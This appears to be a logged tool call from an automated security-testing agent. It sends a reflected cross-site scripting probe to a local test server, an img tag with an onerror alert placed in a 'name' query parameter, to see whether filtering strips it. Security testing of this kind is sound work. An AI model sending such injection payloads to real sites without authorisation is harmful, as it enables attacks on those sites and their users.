# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察标签剥离与事件属性是否残留","directly_call_identifier":"reflected_xss_event_probe","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32848","concurrent":1,"keyword":"XSS","query-params":"name=\"\u003e\u003cimg src=x onerror=alert('XSS')\u003e","timeout":10},"next_movements":[{"id":"reflected_xss_name_test","op":"doing"}]}
```

